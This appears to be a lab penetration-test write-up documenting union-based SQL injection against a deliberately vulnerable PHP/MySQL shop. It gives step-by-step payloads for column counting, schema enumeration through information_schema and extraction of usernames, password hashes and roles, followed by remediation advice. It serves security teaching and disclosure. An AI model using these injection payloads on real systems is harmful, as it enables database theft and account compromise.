# Union-Based SQL Injection — VulnShop Product Page

**Target:** VulnShop (local lab, PHP/MySQL)
**Endpoint:** `GET /product.php`
**CWE:** CWE-89 (SQL Injection)
**CVSS 3.1:** 7.5 — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

## Summary

The `id` parameter on the product page is concatenated directly into a SQL query with no sanitization or parameterization, allowing a classic UNION-based extraction of the entire application database — including user credentials, roles, and sensitive-looking columns (`credit_card`, `api_token`) — via a single GET parameter.

---

## 1. Discovery

Started on the product page, `product.php?id=2`, and sent `id=2+1`. Since `+` decodes to a space in a URL, the server receives `id = "2 1"` — invalid SQL on its own. The app responded with a full syntax error that exposed the underlying query:

```sql
SELECT * FROM products WHERE id = 2 1 LIMIT 1
```

This single error revealed three things:
- Input goes straight into the query, unescaped
- `id` sits in a plain numeric context (no surrounding quotes)
- A `LIMIT 1` clause would need to be handled later

**Independent confirmation:** sent `id=2-1` and got back product #1 instead of product #2 — proof the value is evaluated arithmetically by the database, not just treated as text.

## 2. Clearing the Trailing Clause

No quote needed closing, so neutralizing `LIMIT 1` just needed a comment:

```
GET /product.php?id=2--+
```

Rendered product #2 cleanly with no error — confirmed the approach.

## 3. Counting Columns

Walked `ORDER BY` upward:

```
ORDER BY 13   → clean
ORDER BY 14   → Unknown column '14' in 'order clause'
```

**13 columns.** (Since the query is `SELECT *` with no `JOIN`, this also implies the table itself has 13 columns.)

## 4. Locating the Reflection Point

Switched to `id=999` (nonexistent) so any text on the page could only come from the injected row:

```sql
UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13
```

Breadcrumb came back as `Home › 6 › 2`. Re-ran with a different number set to rule out coincidence — output shifted identically:

- **Column 2** → product title (rendered in multiple spots)
- **Column 6** → category

## 5. Pulling the Schema

```sql
UNION SELECT 1,database(),3,4,5,6,7,8,9,10,11,12,13
```
→ `vulnshop`

```sql
UNION SELECT 1,GROUP_CONCAT(table_name),3,4,5,6,7,8,9,10,11,12,13
FROM information_schema.tables WHERE table_schema=database()
```

Output was truncated (trailing comma, nothing after it — the signature of `GROUP_CONCAT` hitting its default length cap). Paged through the rest with `SUBSTRING(GROUP_CONCAT(...), offset, length)` across two more requests.

**Result: 47 tables**, including `users`, `api_keys`, `payments`, `otp_codes`, `kyc_documents`.

**`users` table columns:**
```
id, username, email, password, role, full_name, bio, avatar, address,
credit_card, api_token, is_active, created_at, store_credit, loyalty_points,
is_seller, email_verified, twofa_enabled, twofa_code, referral_code, plan,
cover_image, kyc_status, wallet_balance, supercoins, bnpl_limit, bnpl_used
```

## 6. Extracting Data

```sql
UNION SELECT 1,GROUP_CONCAT(username,0x3a,password,0x3a,role),3,4,5,6,7,8,9,10,11,12,13
FROM users
```

**Result (redacted):**
```
admin : <hash> : admin
alice : <hash> : user
bob   : <hash> : user
carol : <hash> : user
new   : <hash> : user
demo  : <hash> : user
```

All six accounts, every password hash, every role.

> **Note on hashes:** 32 hex characters, consistent with MD5, with no salt column anywhere in the schema. This is a format observation only — the hashes were not cracked or otherwise independently verified.

## 7. Sensitive Columns (Not Extracted)

The schema also exposed `credit_card` and `api_token` columns. These are noted as **architectural risks** (storing raw card numbers in the user table is a PCI-DSS violation) but were **not** extracted in this engagement — recorded as schema observations, not confirmed data exposure.

## Scope / What Was Not Done

- No data was modified — every request was read-only
- Only the `users` table was fully extracted; the remaining 46 tables were enumerated by name but not dumped

## Remediation

| Priority | Fix |
|---|---|
| **Critical** | Parameterized queries / prepared statements — closes the entire vulnerability class |
| High | Suppress raw SQL errors in production (the first error leaked the full query) |
| High | Move password hashing to a salted, slow algorithm (bcrypt/argon2) |
| High | Stop storing raw card numbers in the application database |


## Evidence

### 1. Error-based confirmation
![Error-based confirmation revealing query structure](../evidence/01-vulnshop-union/error-disclosure.png)

### 2. Column count discovery (13 columns)
![ORDER BY 13 clean](../evidence/01-vulnshop-union/column-count-13.png)
![ORDER BY 14 error](../evidence/01-vulnshop-union/column-count-14-error.png)

### 3. Reflection Point
![Finding the reflection point in the breadcrumb](../evidence/01-vulnshop-union/reflection-point.png)

### 4. Database name extraction
![Database name 'vulnshop' rendering in the title](../evidence/01-vulnshop-union/database-name.png)

### 5. Data Extraction (Redacted)
![Extracting all user records via GROUP_CONCAT](../evidence/01-vulnshop-union/data-extraction.png)
---
*Disclosed in a local lab environment. No production systems or real user data were involved.*
